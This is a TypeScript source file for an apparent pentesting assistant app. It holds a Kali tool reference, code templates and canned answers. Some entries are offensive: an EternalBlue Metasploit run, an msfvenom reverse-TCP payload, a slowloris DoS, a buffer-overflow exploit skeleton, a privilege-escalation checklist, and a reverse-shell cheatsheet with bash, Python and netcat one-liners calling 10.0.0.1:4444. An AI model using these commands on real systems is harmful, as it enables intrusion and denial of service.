import { KaliTool, CodeTemplate, QuickAction } from '../types';

export const KALI_TOOLS: KaliTool[] = [
  { name: 'nmap', category: 'Recon', description: 'Network discovery and security auditing', usage: 'nmap [options] target', example: 'nmap -sV -sC -O 192.168.1.1' },
  { name: 'masscan', category: 'Recon', description: 'Mass IP port scanner', usage: 'masscan [options] range ports', example: 'masscan -p1-65535 192.168.1.0/24 --rate=1000' },
  { name: 'nikto', category: 'Recon', description: 'Web server vulnerability scanner', usage: 'nikto -h <host>', example: 'nikto -h http://target.com' },
  { name: 'gobuster', category: 'Recon', description: 'Directory/file & DNS busting tool', usage: 'gobuster dir -u <url> -w <wordlist>', example: 'gobuster dir -u http://target.com -w common.txt' },
  { name: 'whatweb', category: 'Recon', description: 'Web technology identifier', usage: 'whatweb <url>', example: 'whatweb https://target.com' },
  { name: 'dnsrecon', category: 'Recon', description: 'DNS enumeration tool', usage: 'dnsrecon -d <domain>', example: 'dnsrecon -d target.com -t std' },
  { name: 'theHarvester', category: 'Recon', description: 'OSINT email and domain harvester', usage: 'theHarvester -d <domain> -b <source>', example: 'theHarvester -d target.com -b google' },
  { name: 'sqlmap', category: 'Exploitation', description: 'Automatic SQL injection tool', usage: 'sqlmap -u <url> [options]', example: 'sqlmap -u "http://target.com/page?id=1" --dbs' },
  { name: 'metasploit', category: 'Exploitation', description: 'Penetration testing framework', usage: 'msfconsole', example: 'use exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS 192.168.1.1\nrun' },
  { name: 'searchsploit', category: 'Exploitation', description: 'Exploit-DB offline search', usage: 'searchsploit <keyword>', example: 'searchsploit apache 2.4' },
  { name: 'crackmapexec', category: 'Exploitation', description: 'Swiss army knife for pentesting', usage: 'crackmapexec <proto> <target>', example: 'crackmapexec smb 192.168.1.0/24 -u admin -p pass' },
  { name: 'hydra', category: 'Password', description: 'Online password brute-force', usage: 'hydra -l <user> -P <wordlist> <target> <proto>', example: 'hydra -l admin -P rockyou.txt ssh://192.168.1.1' },
  { name: 'john', category: 'Password', description: 'John the Ripper password cracker', usage: 'john [options] <file>', example: 'john --wordlist=rockyou.txt hash.txt' },
  { name: 'hashcat', category: 'Password', description: 'GPU-accelerated password recovery', usage: 'hashcat -m <type> <hash> <wordlist>', example: 'hashcat -m 0 hash.txt rockyou.txt' },
  { name: 'hashid', category: 'Password', description: 'Identify hash types', usage: 'hashid <hash>', example: 'hashid 5d41402abc4b2a76b9719d911017c592' },
  { name: 'aircrack-ng', category: 'Wireless', description: 'WiFi security auditing suite', usage: 'aircrack-ng [options] <capture>', example: 'airodump-ng wlan0mon\naircrack-ng -w wordlist.txt capture.cap' },
  { name: 'wifite', category: 'Wireless', description: 'Automated wireless auditing', usage: 'wifite [options]', example: 'wifite --kill --dict rockyou.txt' },
  { name: 'wireshark', category: 'Sniffing', description: 'Network protocol analyzer', usage: 'wireshark', example: 'wireshark &\ntshark -i eth0 -w capture.pcap' },
  { name: 'tcpdump', category: 'Sniffing', description: 'Command-line packet analyzer', usage: 'tcpdump [options]', example: 'tcpdump -i eth0 -w capture.pcap port 80' },
  { name: 'bettercap', category: 'Sniffing', description: 'Network attack framework', usage: 'bettercap -I <iface>', example: 'bettercap -I eth0\nnet.probe on\nnet.sniff on' },
  { name: 'msfvenom', category: 'PostExploit', description: 'Payload generation tool', usage: 'msfvenom -p <payload> [opts]', example: 'msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell.elf' },
  { name: 'volatility', category: 'Forensics', description: 'Memory forensics framework', usage: 'volatility -f <image> <plugin>', example: 'volatility -f memory.dmp windows.pslist' },
  { name: 'binwalk', category: 'Forensics', description: 'Firmware analysis tool', usage: 'binwalk <file>', example: 'binwalk -e firmware.bin' },
  { name: 'ghidra', category: 'ReverseEng', description: 'NSA reverse engineering framework', usage: 'ghidra', example: 'analyzeHeadless /project -import binary' },
  { name: 'radare2', category: 'ReverseEng', description: 'Reverse engineering framework', usage: 'r2 <binary>', example: 'r2 -A binary\naaa\npdf @main' },
  { name: 'slowloris', category: 'Stress', description: 'Low bandwidth DoS tool', usage: 'slowloris <host>', example: 'slowloris target.com -p 80 -s 500' },
];

export const CODE_TEMPLATES: CodeTemplate[] = [
  {
    language: 'python',
    name: 'Port Scanner',
    code: `#!/usr/bin/env python3
import socket, sys
from concurrent.futures import ThreadPoolExecutor

def scan_port(host, port, timeout=1.0):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            return (port, s.connect_ex((host, port)) == 0)
    except Exception:
        return (port, False)

def port_scan(host, ports, threads=100):
    with ThreadPoolExecutor(max_workers=threads) as exe:
        results = [f.result() for f in [exe.submit(scan_port, host, p) for p in ports]]
    return results

if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    print(f"Scanning {target}...")
    results = port_scan(target, range(1, 1025))
    open_ports = [p for p, ok in results if ok]
    print(f"Open ports: {open_ports}")`,
    description: 'Multi-threaded port scanner'
  },
  {
    language: 'bash',
    name: 'Recon Script',
    code: `#!/bin/bash
TARGET="$1"
DIR="recon_\${TARGET}_$(date +%Y%m%d_%H%M%S)"
[ -z "$TARGET" ] && { echo "Usage: $0 <domain>"; exit 1; }
mkdir -p "$DIR"
echo "[+] Recon on: $TARGET"
echo "[*] DNS..." && dnsrecon -d "$TARGET" -t std > "$DIR/dns.txt" 2>&1
echo "[*] Subdirs..." && gobuster dir -u "https://$TARGET" -w common.txt -o "$DIR/paths.txt" 2>&1
echo "[*] Ports..." && nmap -sV -sC --top-ports 1000 "$TARGET" > "$DIR/nmap.txt" 2>&1
echo "[*] Nikto..." && nikto -h "https://$TARGET" -o "$DIR/nikto.txt" 2>&1
echo "[+] Done! Results in $DIR/"`,
    description: 'Automated Kali reconnaissance'
  },
  {
    language: 'python',
    name: 'Exploit Template',
    code: `#!/usr/bin/env python3
import socket, struct, argparse

class Exploit:
    def __init__(self, rhost, rport):
        self.rhost, self.rport, self.sock = rhost, rport, None

    def connect(self):
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(10)
            self.sock.connect((self.rhost, self.rport))
            print(f"[+] Connected to {self.rhost}:{self.rport}")
            return True
        except Exception as e:
            print(f"[-] Failed: {e}")
            return False

    def run(self):
        if not self.connect(): return
        payload = self.generate_payload()
        print(f"[+] Sending {len(payload)} bytes...")
        self.sock.send(payload)
        try:
            r = self.sock.recv(4096)
            if r: print(f"[+] Response: {r[:200]}")
        except socket.timeout:
            print("[*] Timeout - may have worked")
        self.sock.close()

    def generate_payload(self):
        offset = 200
        eip = struct.pack("<I", 0xdeadbeef)
        return b"A" * offset + eip + b"\\x90" * 50

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("rhost"); p.add_argument("rport", type=int)
    a = p.parse_args()
    Exploit(a.rhost, a.rport).run()`,
    description: 'Structured exploit template'
  },
];

export const QUICK_ACTIONS: QuickAction[] = [
  { id: 'debug', label: '🐛 Debug Code', prompt: 'Debug and fix the following code. Identify all errors, explain each issue, and provide the corrected version:\n\n' },
  { id: 'explain', label: '📖 Explain Code', prompt: 'Explain the following code in detail. Break down what each section does:\n\n' },
  { id: 'optimize', label: '⚡ Optimize', prompt: 'Optimize the following code for better performance:\n\n' },
  { id: 'security', label: '🔒 Security Audit', prompt: 'Perform a security audit on the following code:\n\n' },
  { id: 'convert', label: '🔄 Convert', prompt: 'Convert the following code to a different programming language:\n\n' },
  { id: 'script', label: '📝 Generate Script', prompt: 'Generate a complete script for the following requirement:\n\n' },
  { id: 'payload', label: '💣 Payload Help', prompt: 'Help generate a security testing payload for authorized pentesting:\n\n' },
  { id: 'reverse', label: '🔍 Reverse Eng', prompt: 'Reverse engineer the following code/binary:\n\n' },
];

export const ERROR_PATTERNS: Record<string, { pattern: RegExp; fix: string; explanation: string }[]> = {
  python: [
    { pattern: /IndentationError/, fix: 'Use consistent 4-space indentation. Never mix tabs and spaces.', explanation: 'Python requires consistent indentation.' },
    { pattern: /ModuleNotFoundError/, fix: 'Install missing module: pip install <module_name>', explanation: 'Module not installed.' },
    { pattern: /FileNotFoundError/, fix: 'Verify path exists. Use os.path.exists() before accessing.', explanation: 'File path does not exist.' },
    { pattern: /PermissionError/, fix: 'Run with sudo or chmod the file.', explanation: 'Insufficient permissions.' },
    { pattern: /KeyError/, fix: 'Check key with dict.get() or "key in dict".', explanation: 'Dictionary key missing.' },
    { pattern: /RecursionError/, fix: 'Add base case or increase sys.setrecursionlimit().', explanation: 'Maximum recursion depth exceeded.' },
  ],
  bash: [
    { pattern: /command not found/, fix: 'Install: sudo apt install <package>', explanation: 'Command not installed.' },
    { pattern: /Permission denied/, fix: 'chmod +x <script> or run with sudo.', explanation: 'No execute permission.' },
    { pattern: /No such file or directory/, fix: 'Verify path. Linux paths are case-sensitive.', explanation: 'Path does not exist.' },
    { pattern: /syntax error near unexpected token/, fix: 'Fix line endings: dos2unix <script>', explanation: 'Windows CRLF line endings.' },
  ],
  c: [
    { pattern: /segfault|segmentation fault/i, fix: 'Check null pointers, buffer overflows. Use gdb/valgrind.', explanation: 'Memory access violation.' },
    { pattern: /undefined reference/, fix: 'Ensure function defined and linked properly.', explanation: 'Linker cannot find symbol.' },
    { pattern: /implicit declaration/, fix: 'Include the appropriate header file.', explanation: 'Missing #include.' },
  ],
};

export const LINUX_COMMANDS: Record<string, string> = {
  'ls -la': 'List all files with details',
  'find / -name "file" 2>/dev/null': 'Search filesystem for file',
  'grep -r "pattern" /path': 'Recursively search for pattern',
  'chmod 755 file': 'Set rwxr-xr-x permissions',
  'ifconfig / ip a': 'Show network interfaces',
  'netstat -tlnp': 'Show listening ports',
  'nc -lvnp port': 'Netcat listener on port',
  'ps aux': 'List all processes',
  'sudo -l': 'List sudo privileges',
  'uname -a': 'System information',
  'cat /etc/os-release': 'OS info',
  'iptables -L -n -v': 'List firewall rules',
  'msfconsole': 'Start Metasploit',
  'searchsploit keyword': 'Search Exploit-DB',
};

export function getBuiltInResponse(query: string): string | null {
  const q = query.toLowerCase().trim();

  for (const tool of KALI_TOOLS) {
    if (q.includes(tool.name.toLowerCase()) && (q.includes('help') || q.includes('how') || q.includes('use') || q.includes('what'))) {
      return `## 🔧 ${tool.name}\n\n**Category:** ${tool.category}\n**Description:** ${tool.description}\n\n### Usage\n\`\`\`bash\n${tool.usage}\n\`\`\`\n\n### Example\n\`\`\`bash\n${tool.example}\n\`\`\`\n\n⚠️ Only use on systems you have authorization to test.`;
    }
  }

  for (const [, patterns] of Object.entries(ERROR_PATTERNS)) {
    for (const { pattern, fix, explanation } of patterns) {
      if (pattern.test(query)) {
        return `## 🔍 Error Analysis\n\n**Error:** ${pattern.source}\n\n### Explanation\n${explanation}\n\n### Fix\n\`\`\`bash\n${fix}\n\`\`\``;
      }
    }
  }

  for (const [cmd, desc] of Object.entries(LINUX_COMMANDS)) {
    const base = cmd.split(' ')[0];
    if (q.includes(base) && (q.includes('what') || q.includes('help'))) {
      return `## 📖 ${cmd}\n\n${desc}\n\n\`\`\`bash\n${cmd}\n\`\`\``;
    }
  }

  if (q.includes('privilege') && q.includes('escal')) {
    return `## 🔓 Privilege Escalation\n\n1. **SUID/SGID**: \`find / -perm -4000 -type f 2>/dev/null\`\n2. **Sudo**: \`sudo -l\`\n3. **Cron**: \`cat /etc/crontab\`\n4. **Kernel**: \`uname -r\` then searchsploit\n5. **Writable files**: \`find / -writable -type f 2>/dev/null\`\n6. **Capabilities**: \`getcap -r / 2>/dev/null\`\n\n⚠️ Authorized testing only!`;
  }

  if (q.includes('reverse') && q.includes('shell')) {
    return `## 🐚 Reverse Shell Cheatsheet\n\n### Bash\n\`\`\`bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n\`\`\`\n\n### Python\n\`\`\`python\nimport socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\n\`\`\`\n\n### Netcat\n\`\`\`bash\nnc -e /bin/sh 10.0.0.1 4444\n\`\`\`\n\n### Listener\n\`\`\`bash\nnc -lvnp 4444\n\`\`\``;
  }

  if (q.includes('tool') && q.includes('list')) {
    const cats = [...new Set(KALI_TOOLS.map(t => t.category))];
    let r = `## 🛠️ Kali Tools Reference\n\n`;
    for (const c of cats) {
      r += `### ${c}\n`;
      KALI_TOOLS.filter(t => t.category === c).forEach(t => { r += `- **${t.name}** — ${t.description}\n`; });
      r += '\n';
    }
    return r;
  }

  return null;
}
